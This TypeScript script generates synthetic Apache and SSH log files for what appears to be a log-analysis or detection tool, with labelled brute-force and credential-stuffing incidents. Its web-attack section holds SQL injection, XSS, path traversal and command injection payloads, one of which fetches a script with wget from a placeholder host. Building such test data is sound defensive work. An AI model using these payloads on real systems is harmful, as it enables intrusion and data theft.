import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { apacheLine, benignUa, benignWebRequest, ipv4, makeRng, sshLine, urlEnc, type Rng } from './loggen';

const OUT = join(__dirname, '..', 'public', 'samples');
const START = Date.UTC(2024, 2, 5, 8, 0, 0);

function webLines(r: Rng, n: number, ips: string[], t0: number, spanMs: number) {
  return Array.from({ length: n }, () => {
    const t = t0 + Math.floor(r.next() * spanMs);
    const req = benignWebRequest(r);
    return { t, line: apacheLine({ ip: r.pick(ips), t, ...req, ua: benignUa(r, req.path) }) };
  });
}

const sorted = (xs: { t: number; line: string }[]) => xs.sort((a, b) => a.t - b.t).map((x) => x.line);

function cleanApache(): string[] {
  const r = makeRng(1001);
  const ips = Array.from({ length: 25 }, () => ipv4(r));
  return sorted(webLines(r, 200, ips, START, 3_600_000));
}

function webAttack(): string[] {
  const r = makeRng(2002);
  const ips = Array.from({ length: 25 }, () => ipv4(r));
  const out = webLines(r, 160, ips, START, 3_600_000);
  const one = (ip: string, path: string, ua: string, status = 200) => {
    const t = START + Math.floor(r.next() * 3_600_000);
    out.push({ t, line: apacheLine({ ip, t, path, status, ua }) });
  };
  const UA = 'Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0';
  const sqli = ["/products?id=1' OR '1'='1", '/products?id=1 UNION SELECT username,password FROM users--', "/login?user=admin'--", '/item?id=1; DROP TABLE users', "/search?q=' AND SLEEP(5)--", '/item?id=1 AND 1=1 UNION ALL SELECT NULL,table_name FROM information_schema.tables'];
  const xss = ['/search?q=<script>alert(1)</script>', '/comment?text=<img src=x onerror=alert(document.cookie)>', '/redirect?url=javascript:alert(1)', '/profile?name=<svg onload=alert(1)>'];
  const trav = ['/download?file=../../../../etc/passwd', '/download?file=..%2f..%2f..%2fetc%2fpasswd', '/static/..%2f..%2f..%2fwindows%2fwin.ini', '/view?page=....//....//etc/passwd'];
  const cmd = ['/ping?host=8.8.8.8;cat /etc/passwd', '/ping?host=8.8.8.8|id', '/ping?host=$(whoami)', '/ping?host=x && wget http://198.51.100.5/a.sh'];
  const attackers = Array.from({ length: 6 }, () => ipv4(r));
  for (const [list, n] of [[sqli, 22], [xss, 20], [trav, 16], [cmd, 16]] as const) {
    for (let i = 0; i < n; i++) {
      const p = r.pick(list);
      one(r.pick(attackers), r.chance(0.5) ? urlEnc(p) : p, UA, r.pick([200, 403, 500]));
    }
  }
  const sqlmapIp = ipv4(r);
  for (let i = 0; i < 8; i++) one(sqlmapIp, urlEnc(`/product?id=${i}' AND (SELECT ${r.int(1000, 9999)} FROM (SELECT(SLEEP(5)))x)--`), 'sqlmap/1.7.11#stable (https://sqlmap.org)', 500);
  const niktoIp = ipv4(r);
  for (const p of ['/', '/.env', '/admin/', '/phpmyadmin/', '/cgi-bin/test.cgi', '/backup.zip', '/wp-login.php', '/server-status']) one(niktoIp, p, 'Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:000123)', 404);
  return sorted(out).slice(0, 250);
}

function sshLog(): string[] {
  const r = makeRng(3003);
  const out: { t: number; line: string }[] = [];
  const add = (t: number, msg: string) => out.push({ t, line: sshLine(t, msg, r.int(1000, 30000)) });
  const users = ['alice', 'bob', 'deploy', 'carol'];
  // normal sessions
  for (let i = 0; i < 36; i++) {
    const t = START + r.int(0, 3_600_000);
    const u = r.pick(users);
    const ip = `10.0.0.${r.int(2, 20)}`;
    if (r.chance(0.2)) add(t - 5000, `Failed password for ${u} from ${ip} port ${r.int(30000, 60000)} ssh2`);
    add(t, `Accepted ${r.pick(['publickey', 'password'])} for ${u} from ${ip} port ${r.int(30000, 60000)} ssh2`);
    add(t + r.int(60_000, 600_000), `Disconnected from user ${u} ${ip} port ${r.int(30000, 60000)}`);
  }
  const burst = (ip: string, t0: number, n: number, pick: () => string, gap: [number, number]) => {
    let t = t0;
    for (let i = 0; i < n; i++, t += r.int(gap[0], gap[1])) {
      const u = pick();
      add(t, `Failed password for ${['root', 'admin'].includes(u) ? '' : 'invalid user '}${u} from ${ip} port ${r.int(30000, 60000)} ssh2`);
    }
    return t;
  };
  const a = ipv4(r), b = ipv4(r), c = ipv4(r), d = ipv4(r);
  const endA = burst(a, START + 600_000, 45, () => 'root', [1000, 3000]);
  burst(b, START + 1_800_000, 25, () => 'admin', [2000, 4000]);
  const names = ['test', 'oracle', 'ubuntu', 'postgres', 'git', 'ftp', 'user', 'guest', 'pi', 'jenkins', 'www', 'mysql'];
  burst(c, START + 2_400_000, 30, () => r.pick(names), [2000, 6000]);
  burst(d, START + 3_000_000, 20, () => r.pick(names), [2000, 6000]);
  add(endA + 4000, `Accepted password for root from ${a} port ${r.int(30000, 60000)} ssh2`);
  add(endA + 120_000, `Disconnected from user root ${a} port ${r.int(30000, 60000)}`);
  return sorted(out).slice(0, 200);
}

function sampleInvestigation(): string[] {
  const out: { t: number; line: string }[] = [];
  const t0 = Date.UTC(2026, 2, 14, 9, 0, 0);
  let pid = 4100;
  const add = (offsetSec: number, msg: string) => {
    pid += 3;
    out.push({ t: t0 + offsetSec * 1000, line: sshLine(t0 + offsetSec * 1000, msg, pid) });
  };

  // Plausible benign office NAT activity (10.10.4.25): 3 known engineers, 3 occasional typos amid 9 successful logins
  add(10, 'Accepted publickey for alice from 10.10.4.25 port 51204 ssh2');
  add(75, 'Failed password for bob from 10.10.4.25 port 51240 ssh2');
  add(84, 'Accepted password for bob from 10.10.4.25 port 51242 ssh2');
  add(150, 'Accepted publickey for carol from 10.10.4.25 port 51310 ssh2');
  add(220, 'Disconnected from user alice 10.10.4.25 port 51204');
  add(310, 'Accepted publickey for alice from 10.10.4.25 port 51408 ssh2');
  add(415, 'Failed password for carol from 10.10.4.25 port 51488 ssh2');
  add(426, 'Accepted password for carol from 10.10.4.25 port 51490 ssh2');
  add(520, 'Accepted publickey for bob from 10.10.4.25 port 51520 ssh2');
  add(615, 'Accepted publickey for alice from 10.10.4.25 port 51602 ssh2');
  add(690, 'Failed password for alice from 10.10.4.25 port 51655 ssh2');
  add(702, 'Accepted password for alice from 10.10.4.25 port 51657 ssh2');
  add(780, 'Accepted publickey for carol from 10.10.4.25 port 51700 ssh2');
  add(840, 'Accepted publickey for bob from 10.10.4.25 port 51740 ssh2');
  add(890, 'Disconnected from user bob 10.10.4.25 port 51740');

  // Benign automated backup key login from internal host (10.10.8.12)
  add(120, 'Accepted publickey for backup-svc from 10.10.8.12 port 44102 ssh2');
  add(195, 'Disconnected from user backup-svc 10.10.8.12 port 44102');
  add(720, 'Accepted publickey for backup-svc from 10.10.8.12 port 44210 ssh2');
  add(790, 'Disconnected from user backup-svc 10.10.8.12 port 44210');

  // Incident 1 (Critical): Focused SSH brute force on single account (root) followed by successful compromise (SSH-001 + SSH-003)
  const attacker1 = '198.51.100.44';
  for (let i = 0; i < 14; i++) {
    add(180 + i * 3, `Failed password for root from ${attacker1} port ${42100 + i * 7} ssh2`);
  }
  add(224, `Accepted password for root from ${attacker1} port 42210 ssh2`);
  add(365, `Disconnected from user root ${attacker1} port 42210`);

  // Incident 2 (High): Credential stuffing spraying 9 distinct accounts from one IP, 0 successes (SSH-002)
  const attacker2 = '203.0.113.88';
  const sprayedUsers = ['admin', 'oracle', 'postgres', 'ubuntu', 'git', 'deploy', 'jenkins', 'test', 'backup', 'admin', 'ubuntu', 'deploy'];
  for (let i = 0; i < sprayedUsers.length; i++) {
    const u = sprayedUsers[i];
    const invalid = !['admin', 'deploy'].includes(u);
    add(460 + i * 4, `Failed password for ${invalid ? 'invalid user ' : ''}${u} from ${attacker2} port ${39010 + i * 11} ssh2`);
  }

  // Incident 3 (High): Focused brute force on single account (deploy) with no successful login (SSH-001)
  const attacker3 = '192.0.2.71';
  for (let i = 0; i < 8; i++) {
    add(640 + i * 4, `Failed password for deploy from ${attacker3} port ${48020 + i * 5} ssh2`);
  }

  return sorted(out);
}

mkdirSync(OUT, { recursive: true });
const files: [string, string[]][] = [
  ['clean-apache.log', cleanApache()],
  ['web-attack-apache.log', webAttack()],
  ['ssh-bruteforce.log', sshLog()],
  ['sample-investigation.log', sampleInvestigation()],
];
for (const [name, lines] of files) {
  writeFileSync(join(OUT, name), lines.join('\n') + '\n');
  console.log(`${name}: ${lines.length} lines`);
}
